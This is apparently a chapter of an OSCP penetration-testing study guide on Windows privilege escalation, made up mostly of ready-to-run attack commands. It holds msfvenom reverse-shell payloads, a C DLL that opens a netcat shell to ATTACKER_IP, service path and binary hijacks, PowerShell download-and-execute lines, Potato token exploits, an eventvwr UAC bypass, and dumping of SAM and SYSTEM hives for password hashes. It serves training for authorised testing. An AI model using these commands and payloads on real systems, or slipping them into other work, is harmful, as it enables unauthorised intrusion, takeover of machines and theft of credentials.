# 16 — Windows Privilege Escalation

> Windows privilege escalation is a core OSCP skill. This section covers escalating from a standard user to SYSTEM/Administrator using service misconfigurations, token abuse, registry exploits, and more.

---

## Learning Objectives

- Enumerate Windows targets for privilege escalation paths
- Exploit service misconfigurations (unquoted paths, weak permissions, writable binaries)
- Abuse Windows tokens and privileges (SeImpersonate, SeBackup)
- Exploit registry-based escalation vectors (AlwaysInstallElevated, AutoRuns)
- Use DLL hijacking and search order abuse
- Leverage automated tools (WinPEAS, PowerUp, Seatbelt)

---

## 16.1 — Windows Enumeration

### Manual Enumeration

```cmd
:: === IDENTITY ===
whoami
whoami /priv                    ← CRITICAL: check for SeImpersonate, SeBackup, etc.
whoami /all                     Full user info including groups and privileges
net user %USERNAME%
net localgroup Administrators

:: === SYSTEM INFO ===
systeminfo                      OS version, hotfixes, architecture
hostname

:: === USERS & GROUPS ===
net user                        All local users
net localgroup                  All local groups
net localgroup Administrators   Who is admin?

:: === NETWORK ===
ipconfig /all
netstat -ano                    Listening ports + PIDs
arp -a
route print

:: === SERVICES ===
sc query state= all             All services
wmic service get name,startname,pathname    Service paths + run-as user
tasklist /svc                   Running processes + services

:: === INSTALLED SOFTWARE ===
wmic product get name,version
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall" /s | findstr "DisplayName"

:: === SCHEDULED TASKS ===
schtasks /query /fo TABLE /nh

:: === STORED CREDENTIALS ===
cmdkey /list                    Saved credentials
dir C:\Users\*\AppData\Local\Microsoft\Credentials\*

:: === INTERESTING FILES ===
dir /s /b C:\Users\*.txt C:\Users\*.ini C:\Users\*.cfg C:\Users\*.conf 2>nul
findstr /si "password" C:\*.xml C:\*.ini C:\*.txt C:\*.cfg 2>nul
```

### PowerShell Enumeration

```powershell
# System info
Get-ComputerInfo | Select-Object OsName, OsVersion, OsBuildNumber

# Services running as SYSTEM with writable paths
Get-WmiObject win32_service | Where-Object {$_.StartName -eq "LocalSystem"} |
    Select-Object Name, PathName, StartMode

# Unquoted service paths
Get-WmiObject win32_service |
    Where-Object {$_.PathName -notlike '*"*' -and $_.PathName -like '* *'} |
    Select-Object Name, PathName

# Check if AlwaysInstallElevated is set
Get-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction SilentlyContinue
Get-ItemProperty -Path "HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction SilentlyContinue
```

### Automated Enumeration

```cmd
:: WinPEAS
certutil -urlcache -split -f http://ATTACKER_IP/winPEASx64.exe C:\Temp\winpeas.exe
C:\Temp\winpeas.exe

:: PowerUp (PowerShell)
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/PowerUp.ps1'); Invoke-AllChecks"

:: Seatbelt (C# — comprehensive)
certutil -urlcache -split -f http://ATTACKER_IP/Seatbelt.exe C:\Temp\sb.exe
C:\Temp\sb.exe -group=all

:: SharpUp
C:\Temp\SharpUp.exe audit
```

---

## 16.2 — Service Exploits

### Unquoted Service Paths

```
# If a service path is: C:\Program Files\My App\Service\binary.exe
# And it's NOT quoted, Windows will try (in order):
# 1. C:\Program.exe
# 2. C:\Program Files\My.exe
# 3. C:\Program Files\My App\Service\binary.exe

# Check for unquoted paths:
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows" | findstr /i /v """

# Exploit: if you can write to C:\Program Files\My App\
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f exe -o Service.exe
# Copy to: C:\Program Files\My App\Service.exe
# Restart service:
sc stop "ServiceName"
sc start "ServiceName"
```

### Weak Service Permissions

```cmd
:: Check service permissions with accesschk (Sysinternals)
accesschk.exe /accepteula -uwcqv "Authenticated Users" *
accesschk.exe /accepteula -uwcqv "BUILTIN\Users" *
accesschk.exe /accepteula -uwcqv "Everyone" *

:: If you have SERVICE_CHANGE_CONFIG permission:
sc config "VulnService" binpath= "C:\Temp\shell.exe"
sc stop "VulnService"
sc start "VulnService"

:: Or point to netcat reverse shell:
sc config "VulnService" binpath= "C:\Temp\nc.exe -e cmd.exe ATTACKER_IP 443"
```

### Writable Service Binary

```cmd
:: Check if you can write to the service binary location
icacls "C:\Path\To\service.exe"
:: Look for: (F) Full control, (M) Modify, (W) Write for your user/group

:: Replace the binary
move "C:\Path\To\service.exe" "C:\Path\To\service.exe.bak"
copy C:\Temp\shell.exe "C:\Path\To\service.exe"
sc stop "ServiceName" && sc start "ServiceName"
```

### DLL Hijacking

```
# If a service loads a DLL from a writable location, or a DLL doesn't exist:
# Use Process Monitor (procmon) to find "NAME NOT FOUND" DLL loads

# Generate a malicious DLL:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f dll -o hijack.dll

# Or write a custom DLL:
```

```c
// hijack.c — compile with: x86_64-w64-mingw32-gcc hijack.c -shared -o hijack.dll
#include <windows.h>
BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        system("C:\\Temp\\nc.exe -e cmd.exe ATTACKER_IP 443");
    }
    return TRUE;
}
```

```cmd
:: Place the DLL in the path the service searches
:: Restart the service
sc stop "ServiceName" && sc start "ServiceName"
```

---

## 16.3 — Token Impersonation (SeImpersonatePrivilege)

> If `whoami /priv` shows `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege`, you can escalate to SYSTEM. This is extremely common on IIS/MSSQL/service accounts.

### PrintSpoofer (Windows 10 / Server 2016–2019)

```cmd
:: Download PrintSpoofer
certutil -urlcache -split -f http://ATTACKER_IP/PrintSpoofer64.exe C:\Temp\ps.exe

:: Get a SYSTEM shell
C:\Temp\ps.exe -i -c cmd
C:\Temp\ps.exe -i -c "C:\Temp\nc.exe -e cmd.exe ATTACKER_IP 443"
```

### GodPotato (Universal — Windows 8 to 11, Server 2012 to 2022)

```cmd
C:\Temp\GodPotato.exe -cmd "C:\Temp\nc.exe -e cmd.exe ATTACKER_IP 443"
```

### JuicyPotato (Windows 7/8/Server 2008/2012/2016)

```cmd
C:\Temp\JuicyPotato.exe -l 1337 -p C:\Temp\nc.exe -a "-e cmd.exe ATTACKER_IP 443" -t *
```

### RoguePotato (Windows 10 / Server 2019)

```cmd
:: On attacker: set up socat redirect
socat tcp-listen:135,reuseaddr,fork tcp:TARGET_IP:9999

:: On target:
C:\Temp\RoguePotato.exe -r ATTACKER_IP -l 9999 -e "C:\Temp\nc.exe -e cmd.exe ATTACKER_IP 443"
```

---

## 16.4 — Registry Exploits

### AlwaysInstallElevated

```cmd
:: Check if enabled (both keys must be set to 1)
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: If both return 0x1:
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=443 -f msi -o shell.msi
:: Transfer shell.msi to target
msiexec /quiet /qn /i C:\Temp\shell.msi
```

### AutoRun Programs

```cmd
:: Check for writable AutoRun locations
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run

:: If a run entry points to a binary you can replace:
:: Replace it with your payload, wait for login / reboot
```

### Saved Credentials

```cmd
:: Check for stored credentials
cmdkey /list

:: If "Target: Domain:interactive=WORKSTATION\admin" exists:
runas /savecred /user:admin "C:\Temp\nc.exe -e cmd.exe ATTACKER_IP 443"
```

---

## 16.5 — Other Escalation Vectors

### Scheduled Tasks

```cmd
:: List scheduled tasks with full detail
schtasks /query /fo LIST /v | findstr /i "task to run\|run as user\|next run"

:: Check if you can overwrite the script/binary a task runs:
icacls "C:\Path\To\scheduled_script.bat"
:: If writable → inject reverse shell
```

### UAC Bypass

```powershell
# Eventvwr.exe bypass (common in OSCP)
# Uses the auto-elevating behavior of eventvwr.exe
# 1. Set a registry key that eventvwr.exe reads:
New-Item "HKCU:\Software\Classes\mscfile\shell\open\command" -Force
Set-ItemProperty "HKCU:\Software\Classes\mscfile\shell\open\command" -Name "(Default)" -Value "cmd.exe /c C:\Temp\nc.exe -e cmd.exe ATTACKER_IP 443"

# 2. Launch eventvwr
Start-Process eventvwr.exe
```

### Passwords in Unattend/Sysprep Files

```cmd
:: Common locations for cleartext/base64 passwords
type C:\Windows\Panther\unattend.xml
type C:\Windows\Panther\Unattended.xml
type C:\Windows\Panther\unattend\unattend.xml
type C:\Windows\system32\sysprep\sysprep.xml
type C:\Windows\system32\sysprep\Panther\unattend.xml
```

### SeBackupPrivilege

```cmd
:: If whoami /priv shows SeBackupPrivilege:
:: You can read any file, including SAM/SYSTEM hives

reg save HKLM\SAM C:\Temp\sam
reg save HKLM\SYSTEM C:\Temp\system
:: Transfer to attacker:
impacket-secretsdump -sam sam -system system LOCAL
```

---

## Privilege Escalation Decision Tree

```mermaid
flowchart TD
    Start[Low-privilege shell] --> Privs{whoami /priv}
    Privs -->|SeImpersonate| Potato[PrintSpoofer/GodPotato → SYSTEM]
    Privs -->|SeBackup| Backup[Dump SAM/SYSTEM → crack hashes]
    Privs -->|No special privs| Services{Service misconfigs?}
    Services -->|Unquoted path| Unquoted[Place binary in gap]
    Services -->|Weak permissions| WeakSvc[Change binary path]
    Services -->|Writable binary| WriteSvc[Replace binary]
    Services -->|Nothing| Registry{Registry checks?}
    Registry -->|AlwaysInstallElevated| MSI[Install malicious .msi]
    Registry -->|AutoRun writable| AutoRun[Replace AutoRun binary]
    Registry -->|Saved creds| RunAs[runas /savecred]
    Registry -->|Nothing| Tasks{Scheduled tasks?}
    Tasks -->|Writable script| TaskExploit[Inject into script]
    Tasks -->|Nothing| DLL[DLL hijacking search]
    DLL -->|Nothing| Creds[Search for cleartext creds]
    Creds -->|Nothing| Kernel[Kernel exploit — last resort]
    
    style Start fill:#3498db,color:#fff
    style Potato fill:#27ae60,color:#fff
    style Kernel fill:#e74c3c,color:#fff
```

---

## Examples

| File | Description |
|------|-------------|
| [windows-privesc-checklist.md](examples/windows-privesc-checklist.md) | Step-by-step Windows privilege escalation checklist |

---

**Next → [17 - Active Directory Attacks](../17-active-directory-attacks/README.md)**
